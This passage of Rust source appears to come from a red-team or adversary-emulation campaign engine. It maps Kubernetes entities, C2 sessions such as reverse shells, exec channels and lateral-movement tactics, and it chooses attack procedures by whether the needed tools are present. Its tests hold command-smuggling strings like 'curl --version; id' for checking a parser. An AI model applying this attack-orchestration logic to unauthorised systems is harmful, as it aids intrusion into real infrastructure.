        updates.attribute_unattributed(crate::KnowledgeProvenance::Action);
        let rules = default_rules();
        updates = run_rules_fixpoint(self, &rules, updates);

        // Settle observed/created/updated while the campaign still reflects the
        // state *before* this execution — `apply_facts` inserts, after which
        // every entity looks like one we already knew.
        updates.resolve_outcomes(|id| self.entities.contains_id(id));

        // Preserve only concrete relations that were absent before this action.
        // Wildcard capability markers drive inference but are not operator-facing
        // graph discoveries and must not appear in the operation timeline.
        let discovered_relations: Vec<crate::ExecutionRelation> = updates
            .new_relations
            .iter()
            .filter_map(|relation| {
                let (source_id, target_id) = updates.entity_aliases.iter().fold(
                    (relation.source_id().clone(), relation.target_id().clone()),
                    |(source, target), (stale, preferred)| {
                        (
                            if source == *stale {
                                preferred.clone()
                            } else {
                                source
                            },
                            if target == *stale {
                                preferred.clone()
                            } else {
                                target
                            },
                        )
                    },
                );
                if target_id.0.to_ascii_lowercase().starts_with("all(")
                    || self
                        .graph
                        .targets_of(&source_id, relation.relation_name())
                        .contains(&&target_id)
                {
                    return None;
                }
                let summary = ran_domain::RelationSummary::from_relation(relation.as_ref());
                Some(crate::ExecutionRelation {
                    name: summary.name,
                    source_id: source_id.0,
                    target_id: target_id.0,
                    is_exec_channel: summary.is_exec_channel,
                })
            })
            .collect();

        self.apply_facts(&updates);
        self.parse_audits.extend(parse_audits.clone());

        // If a parser detected a semantic failure inside an otherwise-successful
        // transport response (e.g. Kubernetes API 403 Forbidden returned as HTTP
        // 200 with a Status body), override the recorded success flag so the
        // audit log and /api/flow reflect the real outcome.
        let api_error = parse_audits.iter().find(|a| {
            matches!(a.parse_result, ParseResult::KnownFailure)
                && a.detail.starts_with("K8s API error ")
        });
        let mut record = ExecutionRecord::from_execution(cmd, event);
        record.discovered_entities = updates
            .new_entities
            .iter()
            .map(|entity| crate::ExecutionEntity {
                id: entity.entity_id().to_string(),
                name: entity.entity_name().to_string(),
                kind: entity.entity_kind().to_string(),
                outcome: updates.outcome_of(&entity.entity_id()),
                // Effect facts are classified by kind; session attachment does
                // not travel this path (it publishes its own FactsChanged).
                category: crate::FactCategory::from_kind(entity.entity_kind()),
            })
            .collect();
        record.discovered_relations = discovered_relations.clone();
        let (effective_success, effective_fail_reason, effective_partial) =
            if let Some(err_audit) = api_error {
                record.success = false;
                record.partial = false;
                record.fail_reason = err_audit.detail.clone();
                (false, err_audit.detail.clone(), false)
            } else {
                record.partial = partial;
                (event.success, event.fail_reason.clone(), partial)
            };
        self.append_execution_record(record);
        self.complete_open_step(&cmd.id);

        Ok(TtpExecutionProcessing {
            updates,
            discovered_relations,
            parse_audits,
            effective_success,
            effective_fail_reason,
            effective_partial,
        })
    }

    pub fn execute_action(
        &mut self,
        request: ExecuteActionRequest,
        armory: &Armory,
    ) -> Result<ExecuteActionResult, ExecuteActionError> {
        let exec = self.prepare_action(request, armory)?;
        Ok(ExecuteActionResult {
            cmd_id: exec.id.clone(),
            event: ExecutedActionEvent {
                participant: exec.participant.clone(),
                id: exec.id.clone(),
                cmd_id: exec.id,
                ttp: exec.ttp,
                args: exec.args,
                exec_system_id: exec.exec_system_id,
                success: true,
                fail_reason: String::new(),
            },
        })
    }

    /// Commit an inferred fact set into campaign state: entities, entity
    /// aliases and their graph edges.
    ///
    /// `pub(crate)` so tests can drive a fixpoint result into the graph
    /// without staging a whole TTP execution.
    pub(crate) fn apply_facts(&mut self, updates: &FactsUpdate) {
        let cluster_changed = updates.new_entities.iter().any(|entity| {
            entity
                .as_any()
                .downcast_ref::<K8sCluster>()
                .is_some_and(|cluster| !self.entities.contains::<K8sCluster>(&cluster.entity_id()))
        }) || updates.entity_aliases.iter().any(|(stale, preferred)| {
            stale.0.starts_with("k8s/cluster/") || preferred.0.starts_with("k8s/cluster/")
        });
        let changed_namespaces = updates
            .new_entities
            .iter()
            .filter_map(|entity| entity.as_any().downcast_ref::<Namespace>())
            .map(Entity::entity_id)
            .collect::<Vec<_>>();

        for entity in &updates.new_entities {
            let origins = updates
                .entity_provenance
                .get(&entity.entity_id())
                .into_iter()
                .flatten()
                .copied();
            self.insert_entity_with_provenance(entity.as_ref(), origins);
        }

        // Merge entity aliases: transplant graph edges and entity data.
        // Runs after insert_entity so the preferred node already exists.
        for (stale_id, preferred_id) in &updates.entity_aliases {
            self.merge_entity_state(preferred_id, stale_id);
        }

        for rel in &updates.new_relations {
            // Resolve stale entity IDs before inserting into the graph.
            let (src, tgt) = updates.entity_aliases.iter().fold(
                (rel.source_id().clone(), rel.target_id().clone()),
                |(src, tgt), (stale, preferred)| {
                    let src = if src == *stale {
                        preferred.clone()
                    } else {
                        src
                    };
                    let tgt = if tgt == *stale {
                        preferred.clone()
                    } else {
                        tgt
                    };
                    (src, tgt)
                },
            );

            // runs-on: when the new node differs, pick the preferred one and
            // merge the stale node entity into it.
            if rel.relation_name() == "runs-on" {
                let existing_node = self
                    .graph
                    .targets_of(&src, "runs-on")
                    .first()
                    .cloned()
                    .cloned();

                if let Some(old_node) = existing_node {
                    if old_node != tgt {
                        // Prefer the node whose name is Authoritative; fall back to
                        // keeping the existing node when both have equal confidence.
                        let old_confidence = self
                            .entities
                            .find::<K8sNode>(&old_node)
                            .map(|n| n.name_confidence)
                            .unwrap_or(NameConfidence::Derived);
                        let tgt_confidence = self
                            .entities
                            .find::<K8sNode>(&tgt)
                            .map(|n| n.name_confidence)
                            .unwrap_or(NameConfidence::Derived);
                        let preferred_node = if tgt_confidence == NameConfidence::Authoritative
                            && old_confidence != NameConfidence::Authoritative
                        {
                            tgt.clone()
                        } else {
                            old_node.clone()
                        };
                        let stale_node = if preferred_node == old_node {
                            tgt.clone()
                        } else {
                            old_node
                        };
                        self.merge_entity_state(&preferred_node, &stale_node);
                        // Insert edge to preferred node (graph PodSingleNode
                        // invariant removes the old runs-on automatically).
                        self.apply_relation_update(updates, rel.as_ref(), &src, &preferred_node);
                        continue;
                    }
                    // Same node - nothing to do (PodSingleNode invariant will
                    // replace the edge anyway, but we skip the insert).
                    continue;
                }
            }

            self.apply_relation_update(updates, rel.as_ref(), &src, &tgt);
        }

        for removed_id in &updates.removed_entities {
            let canonical_id = EntityId::new(self.canonical_entity_id(&removed_id.0));
            self.remove_entity_by_id(&canonical_id);
        }

        // Keep the stored campaign hierarchy valid even when callers apply a
        // partially constructed fact batch without first running inference.
        // Normal execution already emits these relations through analyzers;
        // this boundary reconciliation is the recovery path for restored or
        // externally assembled state.
        self.reconcile_namespace_cluster_containment(cluster_changed, &changed_namespaces);
    }

    /// Merge every representation of one entity identity into another.
    ///
    /// Keeping graph edges, typed entity data, provenance, and aliases in one
    /// operation prevents callers from updating only part of campaign state.
    fn merge_entity_state(&mut self, preferred_id: &EntityId, stale_id: &EntityId) {
        if preferred_id == stale_id {
            return;
        }

        self.graph.merge_entities(preferred_id, stale_id);
        self.knowledge_provenance
            .merge_entity(stale_id, preferred_id);
        if let Some(label) = self.entity_display_names.remove(stale_id) {
            self.entity_display_names
                .entry(preferred_id.clone())
                .or_insert(label);
        }
        self.record_entity_alias(stale_id, preferred_id);

        if stale_id.0.starts_with("system/") {
            self.merge_unknown_into_system(&preferred_id.0, &stale_id.0);
        } else if preferred_id.0.starts_with("node/") || stale_id.0.starts_with("node/") {
            self.merge_node_entities(&preferred_id.0, &stale_id.0);
        } else if preferred_id.0.starts_with("k8s/cluster/")
            || stale_id.0.starts_with("k8s/cluster/")
        {
            self.merge_cluster_entities(&preferred_id.0, &stale_id.0);
        } else if stale_id.0.contains("/svc/") {
            self.merge_service_entities(&preferred_id.0, &stale_id.0);
        } else {
            self.merge_pod_entities(&preferred_id.0, &stale_id.0);
        }
    }

    fn apply_relation_provenance(
        &mut self,
        updates: &FactsUpdate,
        relation: &dyn ran_domain::Relation,
        source_id: &EntityId,
        target_id: &EntityId,
    ) {
        let original_key = crate::RelationProvenanceKey::from_relation(relation);
        if let Some(origins) = updates.relation_provenance.get(&original_key) {
            let effective_key = crate::RelationProvenanceKey::new(
                relation.relation_name(),
                source_id.0.clone(),
                target_id.0.clone(),
            );
            for origin in origins {
                self.knowledge_provenance
                    .add_relation(effective_key.clone(), *origin);
            }
        }
    }

    fn apply_relation_update(
        &mut self,
        updates: &FactsUpdate,
        relation: &dyn ran_domain::Relation,
        source_id: &EntityId,
        target_id: &EntityId,
    ) {
        let inserted = if source_id == relation.source_id() && target_id == relation.target_id() {
            self.insert_relation(relation)
        } else {
            self.insert_relation_with_ids(source_id, target_id, relation)
        };
        if inserted {
            self.apply_relation_provenance(updates, relation, source_id, target_id);
        }
    }

    fn remove_relation_with_provenance(
        &mut self,
        source_id: &EntityId,
        target_id: &EntityId,
        relation_name: &str,
    ) {
        self.graph.remove_edges(source_id, target_id, relation_name);
        self.knowledge_provenance
            .remove_relation(&crate::RelationProvenanceKey::new(
                relation_name,
                source_id.0.clone(),
                target_id.0.clone(),
            ));
    }

    /// Insert a relation into the graph using explicit (possibly alias-resolved)
    /// source and target IDs rather than the relation's own stored IDs.
    pub(super) fn insert_relation_with_ids(
        &mut self,
        src: &EntityId,
        tgt: &EntityId,
        rel: &dyn ran_domain::Relation,
    ) -> bool {
        // An unqualified scan placeholder temporarily hangs directly off the
        // cluster. If that placeholder is merged into an authoritative Pod,
        // alias resolution can otherwise retarget the temporary relation to
        // the real Pod and replace its more specific namespace parent.
        if rel.relation_name() == "contains"
            && self.entities.find::<K8sCluster>(src).is_some()
            && self
                .entities
                .find::<Pod>(tgt)
                .and_then(Pod::namespace)
                .is_some_and(|namespace| !namespace.is_empty() && namespace != UNKNOWN_NAMESPACE)
        {
            return false;
        }

        use cortex::edge_data_for;
        let summary = ran_domain::RelationSummary::from_relation(rel);
        let mut data = edge_data_for(
            rel.relation_name(),
            summary.envelope,
            summary.output_transform,
        );
        // Carry session state that lives on the relation but not in the
        // name-keyed `relation_defaults` table. Without this a standalone
        // `c2.session` edge (a reverse shell to an otherwise-unknown host) lands
        // with no `session_id`, so it can never be matched when its session
        // breaks - leaving a dead connection rendered as a live one. Upgrading
        // (never downgrading) `is_exec_channel` also makes a live shell a real
        // exec channel, so path-finding treats it as traversable while healthy
        // and skips it once broken.
        data.session_id = summary.session_id;
        if summary.is_exec_channel {
            data.is_exec_channel = true;
        }
        self.graph.insert_edge(src, tgt, data);

        // When a C2 channel relation is added to a system entity, ensure
        // access_level reflects at least Exec so the field stays consistent.
        if rel.grants_target_execution() {
            if let Some(pod) = self.entities.find_mut::<Pod>(tgt) {
                if pod.system.access_level == ran_domain::AccessLevel::None {
                    pod.system.access_level = ran_domain::AccessLevel::Exec;
                }
            }
            if let Some(node) = self.entities.find_mut::<K8sNode>(tgt) {
                if node.system.access_level == ran_domain::AccessLevel::None {
                    node.system.access_level = ran_domain::AccessLevel::Exec;
                }
            }
        }
        true
    }

    fn merge_node_entities(&mut self, preferred_id: &str, stale_id: &str) {
        if preferred_id == stale_id {
            return;
        }

        let preferred = EntityId::new(preferred_id);
        let stale = EntityId::new(stale_id);

        let Some(stale_node) = self.entities.get_mut::<K8sNode>().remove(&stale) else {
            return;
        };

        if let Some(preferred_node) = self.entities.find_mut::<K8sNode>(&preferred) {
            preferred_node.merge_from(&stale_node);
        } else {
            self.entities
                .get_mut::<K8sNode>()
                .insert(preferred, stale_node);
        }
    }

    /// Merge a Service parked in the `"?"` namespace into the one that has a
    /// real namespace.
    ///
    /// Both describe the same ClusterIP (that is how
    /// `EnvServicePlacementAnalyzer` matched them), so the env-derived ports
    /// and any other accumulated detail are folded in and the placeholder slot
    /// is cleared.
    fn merge_service_entities(&mut self, preferred_id: &str, stale_id: &str) {
        if preferred_id == stale_id {
            return;
        }

        let preferred = EntityId::new(preferred_id);
        let stale = EntityId::new(stale_id);

        let Some(stale_svc) = self.entities.get_mut::<K8sService>().remove(&stale) else {
            return;
        };

        if let Some(preferred_svc) = self.entities.find_mut::<K8sService>(&preferred) {
            preferred_svc.merge_from(&stale_svc);
        } else {
            self.entities
                .get_mut::<K8sService>()
                .insert(preferred.clone(), stale_svc);
        }

        // While parked, the Service hung directly off the cluster because no
        // namespace could hold it. `merge_entities` above just transplanted
        // that edge onto the placed Service, which is about to get a real
        // `contains(namespace → service)` parent as well. Drop the cluster
        // edge so it has one parent, not two.
        let cluster_ids: Vec<EntityId> = self
            .entities
            .values::<K8sCluster>()
            .map(Entity::entity_id)
            .collect();
        for cluster_id in cluster_ids {
            self.remove_relation_with_provenance(&cluster_id, &preferred, "contains");
        }
    }

    /// Merge a server-derived cluster placeholder into the named cluster that
    /// a later kubeconfig resolved for the same API endpoint.
    fn merge_cluster_entities(&mut self, preferred_id: &str, stale_id: &str) {
        if preferred_id == stale_id {
            return;
        }

        let preferred = EntityId::new(preferred_id);
        let stale = EntityId::new(stale_id);
        let Some(stale_cluster) = self.entities.get_mut::<K8sCluster>().remove(&stale) else {
            return;
        };

        if let Some(preferred_cluster) = self.entities.find_mut::<K8sCluster>(&preferred) {
            preferred_cluster.merge_from(&stale_cluster);
        } else {
            self.entities
                .get_mut::<K8sCluster>()
                .insert(preferred, stale_cluster);
        }
    }

    /// Merge a stale (placeholder) pod into the preferred (real-named) pod.
    ///
    /// All facts accumulated on the stale entity are folded into the preferred
    /// one via `Pod::merge_from`.  The stale entity is removed regardless.
    fn merge_pod_entities(&mut self, preferred_id: &str, stale_id: &str) {
        if preferred_id == stale_id {
            return;
        }

        let preferred = EntityId::new(preferred_id);
        let stale = EntityId::new(stale_id);

        let Some(stale_pod) = self.entities.get_mut::<Pod>().remove(&stale) else {
            return;
        };

        if let Some(preferred_pod) = self.entities.find_mut::<Pod>(&preferred) {
            preferred_pod.merge_from(&stale_pod);
        } else {
            // Preferred entity not yet in the campaign (shouldn't happen in the
            // normal flow, but handle gracefully by keeping the stale data).
            self.entities
                .get_mut::<Pod>()
                .insert(preferred.clone(), stale_pod);
        }

        let has_real_namespace = self
            .entities
            .find::<Pod>(&preferred)
            .and_then(Pod::namespace)
            .is_some_and(|namespace| !namespace.is_empty() && namespace != UNKNOWN_NAMESPACE);
        if has_real_namespace {
            let cluster_ids: Vec<EntityId> = self
                .entities
                .values::<K8sCluster>()
                .map(Entity::entity_id)
                .collect();
            for cluster_id in cluster_ids {
                self.remove_relation_with_provenance(&cluster_id, &preferred, "contains");
            }
        }
    }

    /// Merge an `UnknownSystem` into its now-identified Pod or Node counterpart.
    ///
    /// Called when `IpBasedSystemMergeAnalyzer` matched the two by a shared IP.
    /// The stale `UnknownSystem`'s `SystemInfo` (IPs, binaries, access level,
    /// sessions, etc.) is folded into the preferred entity, then the
    /// `UnknownSystem` slot is cleared.
    fn merge_unknown_into_system(&mut self, preferred_id: &str, stale_id: &str) {
        if preferred_id == stale_id {
            return;
        }

        let stale = EntityId::new(stale_id);
        let preferred = EntityId::new(preferred_id);

        let Some(stale_unknown) = self.entities.get_mut::<UnknownSystem>().remove(&stale) else {
            return;
        };

        if preferred_id.starts_with("node/") {
            if let Some(node) = self.entities.find_mut::<K8sNode>(&preferred) {
                node.system.merge_from(&stale_unknown.system);
            }
        } else if let Some(pod) = self.entities.find_mut::<Pod>(&preferred) {
            pod.system.merge_from(&stale_unknown.system);
        }
    }

    /// Detect when a TTP ran against a derived-name pod and the output
    /// revealed the real pod identity (e.g. from a service-account token).
    ///
    /// A "derived-name" pod is one whose `name_confidence` is [`NameConfidence::Derived`] -
    /// for example a pod whose name was inferred from its IP address during a
    /// network scan.  When a subsequent TTP produces a `Pod` entity whose name
    /// is [`NameConfidence::Authoritative`] (e.g. from a service-account JWT),
    /// this function records an alias `(stale_id, preferred_id)` in `updates`
    /// so that `apply_facts` can transplant all relations to the real entity.
    fn detect_pod_identity_merge(&self, cmd: &ExecTtp, updates: &mut FactsUpdate) {
        // For multi-hop TTPs the C2 sets `cmd.target_id` to the first hop (the
        // pod it kubectl-execs into), NOT the logical target of the TTP.  The
        // original request target is always preserved in args["TARGET_ID"].
        let logical_target = cmd
            .args
            .get("TARGET_ID")
            .map(String::as_str)
            .unwrap_or(&cmd.target_id);

        let stale_id = EntityId::new(logical_target);

        // Only proceed when the execution target is a pod with a derived name.
        let Some(exec_pod) = self.entities.find::<Pod>(&stale_id) else {
            return;
        };
        if exec_pod.meta.name_confidence == NameConfidence::Authoritative {
            return;
        }

        let ns = exec_pod.meta.namespace.as_deref().unwrap_or("");
        if ns.is_empty() {
            return;
        }
        let ns_pod_prefix = format!("ns/{}/pod/", ns);

        // Strategy 1: a new Pod entity with an authoritative name appeared in updates.
        let preferred_from_entity = updates
            .new_entities
            .iter()
            .find(|e| {
                if e.entity_kind() != "Pod" {
                    return false;
                }
                let id = e.entity_id();
                if id == stale_id {
                    return false;
                }
                if !id.0.starts_with(&ns_pod_prefix) {
                    return false;
                }
                // Accept any pod in updates whose name is authoritative.
                e.name_confidence() == NameConfidence::Authoritative
            })
            .map(|e| e.entity_id());

        // Strategy 2: a `uses` relation from an authoritative pod appeared in
        // updates (SA token analysis won't re-emit the pod entity if already known).
        let preferred_from_relation = if preferred_from_entity.is_none() {
            updates
                .new_relations
                .iter()
                .filter(|r| r.relation_name() == "uses")
                .map(|r| r.source_id().clone())
                .find(|id| {
                    *id != stale_id
                        && id.0.starts_with(&ns_pod_prefix)
                        && self
                            .entities
                            .find::<Pod>(id)
                            .map(|p| p.meta.name_confidence == NameConfidence::Authoritative)
                            .unwrap_or(false)
                })
        } else {
            None
        };

        let Some(preferred_id) = preferred_from_entity.or(preferred_from_relation) else {
            return;
        };

        tracing::info!(
            stale = %stale_id.0,
            preferred = %preferred_id.0,
            "merging IP-placeholder pod with discovered real pod identity"
        );
        updates.entity_aliases.insert((stale_id, preferred_id));
    }

    fn select_procedure(
        &self,
        ttp: &Ttp,
        procedure_id: Option<&str>,
        target_id: &str,
        exec_system_id: Option<&str>,
        procedure_plans: &crate::action_resolution::ProcedurePlans,
    ) -> Result<(usize, Procedure), ExecuteActionError> {
        if let Some(duplicate_id) = duplicate_procedure_id(ttp) {
            return Err(ExecuteActionError::InvalidInput(format!(
                "procedure '{}' is ambiguous for action '{}' because its ID is not unique",
                duplicate_id, ttp.id
            )));
        }
        let readiness = |index: usize, procedure: &Procedure| {
            if ProcedureExecutionSemantics::from_definition(procedure).needs_client_plan() {
                procedure_plans[index]
                    .clone()
                    .expect("client definition was planned")
                    .map(|plan| plan.readiness)
            } else {
                Ok(procedure_readiness(
                    ttp,
                    procedure,
                    self,
                    target_id,
                    exec_system_id,
                ))
            }
        };
        if let Some(proc_id) = procedure_id.map(str::trim).filter(|id| !id.is_empty()) {
            let mut matches = ttp
                .procedures
                .iter()
                .enumerate()
                .filter(|(_, procedure)| procedure.id == proc_id);
            let (index, procedure) = matches.next().ok_or_else(|| {
                ExecuteActionError::InvalidInput(format!(
                    "procedure '{}' not found for action '{}'",
                    proc_id, ttp.id
                ))
            })?;
            if matches.next().is_some() {
                return Err(ExecuteActionError::InvalidInput(format!(
                    "procedure '{}' is ambiguous for action '{}' because its ID is not unique",
                    proc_id, ttp.id
                )));
            }
            if readiness(index, procedure)? == ProcedureReadiness::Unavailable {
                let tool =
                    procedure_required_tool(procedure).unwrap_or_else(|| "unknown".to_string());
                return Err(ExecuteActionError::InvalidInput(format!(
                    "procedure '{}' requires tool '{}' which is known to be absent from the execution system",
                    proc_id, tool
                )));
            }
            return Ok((index, procedure.clone()));
        }

        let mut unknown = None;
        let mut planning_error = None;
        for (index, procedure) in ttp.procedures.iter().enumerate() {
            match readiness(index, procedure) {
                Ok(ProcedureReadiness::Ready) => return Ok((index, procedure.clone())),
                Ok(ProcedureReadiness::Unknown) => {
                    unknown.get_or_insert((index, procedure));
                }
                Ok(ProcedureReadiness::Unavailable) => {}
                Err(error) => {
                    planning_error.get_or_insert(error);
                }
            }
        }
        unknown
            .map(|(index, procedure)| (index, procedure.clone()))
            .ok_or_else(|| {
                if let Some(error) = planning_error {
                    return error;
                }
                let reason = if ttp.procedures.is_empty() {
                    format!("No procedure found for action '{}'", ttp.id)
                } else {
                    format!(
                        "no procedure for action '{}' has a required tool available on the execution system",
                        ttp.id
                    )
                };
                ExecuteActionError::InvalidInput(reason)
            })
    }
}

/// Parse a pod entity ID in the canonical form `ns/<namespace>/pod/<name>` and
/// return `(namespace, pod_name)`, or `None` if the format doesn't match.
/// Used to build the inner `kubectl exec` when routing via an intermediate pod.
fn split_pod_entity_id(entity_id: &str) -> Option<(&str, &str)> {
    let mut parts = entity_id.splitn(5, '/');
    let kind_a = parts.next()?;
    let namespace = parts.next()?;
    let kind_b = parts.next()?;
    let pod_name = parts.next()?;
    if parts.next().is_some() {
        return None;
    }
    if kind_a != "ns" || kind_b != "pod" || namespace.is_empty() || pod_name.is_empty() {
        return None;
    }
    Some((namespace, pod_name))
}

/// Returns `true` when the tactic creates a new execution edge rather than
/// requiring one to exist.  For these tactics the command is run FROM an
/// already-compromised source, not TO the target.
fn is_lateral_movement_tactic(tactic: &str) -> bool {
    normalize_tactic(tactic) == "lateral movement"
}

/// Returns `true` when the procedure requires a remote execution channel.
///
/// Local commands (`is_local_command = true`) and operator-side tactics
/// (Reconnaissance, Resource Development) run on the C2 side and do not
/// need a channel to a target system.
fn needs_remote_channel(procedure: &Procedure, tactic: &str) -> bool {
    if procedure.is_local_command == Some(true) {
        return false;
    }
    !matches!(
        normalize_tactic(tactic).as_str(),
        "reconnaissance" | "resource development"
    )
}

fn normalize_tactic(tactic: &str) -> String {
    tactic
        .trim()
        .to_ascii_lowercase()
        .replace(['-', '_'], " ")
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
}

/// Label for the C2-entry traversal hop, reflecting how the backend reaches the
/// first system: over an established session, via a pod-exec (k8s exec API), or
/// a generic remote exec.
fn entry_relation(backend_id: &str, first_hop: &str) -> &'static str {
    if backend_id.starts_with("session/") {
        "session"
    } else if first_hop.contains("/pod/") {
        "pod-exec"
    } else {
        "exec"
    }
}

fn rendered_envelope_payload(envelope: &str, rendered: &str) -> Option<String> {
    let (prefix, suffix) = envelope.split_once("${CMD}")?;
    rendered
        .strip_prefix(prefix)?
        .strip_suffix(suffix)
        .map(ToOwned::to_owned)
}

#[cfg(test)]
mod rendered_envelope_payload_tests {
    use super::{rendered_envelope_payload, simple_shell_tool};

    #[test]
    fn extracts_the_exact_rendered_nested_data() {
        assert_eq!(
            rendered_envelope_payload(
                r#"runner --data "${CMD}""#,
                r#"runner --data "printf \"hello\"""#,
            ),
            Some(r#"printf \"hello\""#.to_string())
        );
    }

    #[test]
    fn declines_commands_that_do_not_match_the_envelope() {
        assert_eq!(rendered_envelope_payload("runner ${CMD}", "other id"), None);
    }

    #[test]
    fn shell_tool_inference_skips_assignments_and_rejects_compound_programs() {
        assert_eq!(
            simple_shell_tool("TASK_VALUE=1 /usr/bin/curl --version"),
            Some("/usr/bin/curl".to_string())
        );
        assert_eq!(simple_shell_tool("TASK_VALUE=1"), None);
        assert_eq!(simple_shell_tool("curl --version; id"), None);
        assert_eq!(simple_shell_tool("value=$(id) curl --version"), None);
        assert_eq!(simple_shell_tool("\"$RAN_REVIEW_TOOL\" --version"), None);
        assert_eq!(simple_shell_tool("~/bin/curl --version"), None);
        assert_eq!(simple_shell_tool("curl-* --version"), None);
        assert_eq!(simple_shell_tool("printf ok"), None);
        assert_eq!(simple_shell_tool("command curl --version"), None);
        assert_eq!(
            simple_shell_tool("/usr/bin/printf ok"),
            Some("/usr/bin/printf".to_string())
        );
    }
}

fn format_exec_chain(backend_id: &str, hops: &[String], exec_target: &str) -> String {
    let mut parts: Vec<String> = vec![backend_id.to_string()];
    parts.extend(hops.iter().cloned());
    if parts.last().map(|p| p.as_str()) != Some(exec_target) {
        parts.push(exec_target.to_string());
    }
    parts.join(" -> ")
}

static CMD_ID_NONCE: AtomicU64 = AtomicU64::new(1);

fn generate_cmd_id() -> String {
    let millis = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis())
        .unwrap_or_default();
    let nonce = CMD_ID_NONCE.fetch_add(1, Ordering::Relaxed);
    format!("cmd-{}-{}", millis, nonce)
}

/// Return the tool name for a procedure, if one is set and non-empty.
fn procedure_tool(procedure: &Procedure) -> Option<&str> {
    procedure.tool.as_deref().filter(|t| !t.trim().is_empty())
}

/// Return the name of the binary a procedure invokes, for use when recording
/// binary presence/absence.
///
/// Resolution order:
/// 1. `procedure.tool` - explicit annotation (e.g. `tool: cat`)
/// 2. The default HTTP adapter for structured requests.
/// 3. Executable in an unambiguous simple shell command.
///
/// Procedure IDs are selectors, not evidence of binary requirements.
fn procedure_binary_name(procedure: &Procedure) -> Option<String> {
    if let Some(tool) = procedure_tool(procedure).filter(|tool| *tool != "k8s-request") {
        return Some(tool.to_string());
    }
    if procedure.k8s_request.is_some() || procedure.http_request.is_some() {
        return Some("curl".to_string());
    }

    simple_shell_tool(&procedure.command)
}

/// Procedure IDs are public request selectors, so duplicates make every
/// recommendation and explicit selection using that ID ambiguous.
pub(crate) fn duplicate_procedure_id(ttp: &Ttp) -> Option<&str> {
    let mut seen = std::collections::HashSet::new();
    ttp.procedures
        .iter()
        .map(|procedure| procedure.id.trim())
        .find(|id| !seen.insert(*id))
}

/// Infer the executable only for a single simple shell command. Leading
/// environment assignments are shell syntax, not binaries. Commands with
/// control operators or multiple statements are deliberately left unknown;
/// those procedures should use the structured `tool` declaration.
pub(crate) fn simple_shell_tool(command: &str) -> Option<String> {
    let command = command.trim();
    if command.is_empty()
        || command.contains(['\n', '\r', ';', '|', '&', '<', '>', '(', ')', '`'])
        || command.contains("$(")
    {
        return None;
    }
    leading_shell_executable(command)
}

/// Resolve the statically known executable at the start of a shell command.
/// Unlike procedure inference, transport provenance may wrap an arbitrarily
/// complex payload, so only the prefix is inspected.
fn leading_shell_executable(command: &str) -> Option<String> {
    let words = shell_words::split(command).ok()?;
    let executable = words.iter().find(|word| !is_shell_assignment(word))?;
    (is_static_shell_executable(executable) && !is_shell_builtin_or_keyword(executable))
        .then(|| executable.clone())
}

fn is_shell_builtin_or_keyword(word: &str) -> bool {
    matches!(
        word,
        "." | ":"
            | "!"
            | "["
            | "{"
            | "}"
            | "alias"
            | "bg"
            | "break"
            | "case"
            | "cd"
            | "command"
            | "continue"
            | "do"
            | "done"
            | "echo"
            | "else"
            | "esac"
            | "eval"
            | "exec"
            | "exit"
            | "export"
            | "false"
            | "fc"
            | "fg"
            | "fi"
            | "for"
            | "getopts"
            | "hash"
            | "if"
            | "jobs"
            | "kill"
            | "local"
            | "printf"
            | "pwd"
            | "read"
            | "readonly"
            | "return"
            | "set"
            | "shift"
            | "test"
            | "then"
            | "times"
            | "trap"
            | "true"
            | "type"
            | "ulimit"
            | "umask"
            | "unalias"
            | "unset"
            | "until"
            | "wait"
            | "while"
    )
}

fn is_static_shell_executable(word: &str) -> bool {
    !word.is_empty()
        && !word.starts_with('~')
        && !word
            .chars()
            .any(|ch| matches!(ch, '$' | '*' | '?' | '[' | ']' | '{' | '}'))
}

fn is_shell_assignment(word: &str) -> bool {
    let Some((name, _)) = word.split_once('=') else {
        return false;
    };
    let mut chars = name.chars();
    chars
        .next()
        .is_some_and(|ch| ch == '_' || ch.is_ascii_alphabetic())
        && chars.all(|ch| ch == '_' || ch.is_ascii_alphanumeric())
}

fn binary_map_key(attempted: &str) -> Option<&str> {
    let attempted = attempted.trim();
    if attempted.is_empty() {
        return None;
    }
    attempted.rsplit('/').find(|part| !part.is_empty())
}

/// Decide whether a missing-tool report invalidates the current fact.
/// A bare-name PATH lookup does not contradict a known non-standard path.
fn missing_binary_invalidates_presence(current: &BinaryPresence, attempted: Option<&str>) -> bool {
    let BinaryPresence::Present(known_path) = current else {
        return true;
    };
    attempted.is_some_and(|attempted| attempted.trim() == known_path)
}

/// Return the binary name used to evaluate a procedure's tool readiness.
pub fn procedure_required_tool(procedure: &Procedure) -> Option<String> {
    procedure_binary_name(procedure)
}

/// Readiness of a procedure's required tool on its physical execution system.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ProcedureReadiness {
    Ready,
    Unknown,
    Unavailable,
}

/// Readiness of an unseen (`Unknown`) tool - a base-rate prior that a tool we
/// haven't checked is present. Below 1.0 so the scorer prefers tools we've
/// *confirmed* present over ones we merely haven't ruled out.
const UNKNOWN_TOOL_READINESS: f32 = 0.7;

/// How runnable a single procedure is on `sys`, in `[0, 1]`:
/// `1.0` if it runs operator-side (no target binary) or its tool is confirmed
/// present, `UNKNOWN_TOOL_READINESS` if the tool's presence is unknown, `0.0` if
/// the tool is known absent.
fn procedure_readiness_on_system(
    procedure: &Procedure,
    tactic: &str,
    sys: &ran_domain::SystemInfo,
) -> ProcedureReadiness {
    if !needs_remote_channel(procedure, tactic) {
        return ProcedureReadiness::Ready;
    }
    match procedure_binary_name(procedure) {
        None => ProcedureReadiness::Ready,
        Some(tool) => match sys.has_binary(&tool) {
            ran_domain::BinaryPresence::Present(_) => ProcedureReadiness::Ready,
            ran_domain::BinaryPresence::Unknown => ProcedureReadiness::Unknown,
            ran_domain::BinaryPresence::Absent => ProcedureReadiness::Unavailable,
        },
    }
}

/// Resolve one procedure's tool readiness for a semantic target and optional
/// physical execution system. Client procedures assess their planned executor;
/// uncertainty about tools never substitutes for a missing execution channel.
pub fn procedure_readiness(
    ttp: &armory::Ttp,
    procedure: &Procedure,
    campaign: &Campaign,
    target_id: &str,
    exec_system_id: Option<&str>,
) -> ProcedureReadiness {
    if ProcedureExecutionSemantics::from_definition(procedure).needs_client_plan() {
        return ClientExecutionPlanner::new(campaign)
            .plan(ttp, procedure, target_id, None, exec_system_id)
            .map(|plan| plan.readiness)
            .unwrap_or(ProcedureReadiness::Unavailable);
    }
    if !needs_remote_channel(procedure, &ttp.tactic) {
        return ProcedureReadiness::Ready;
    }
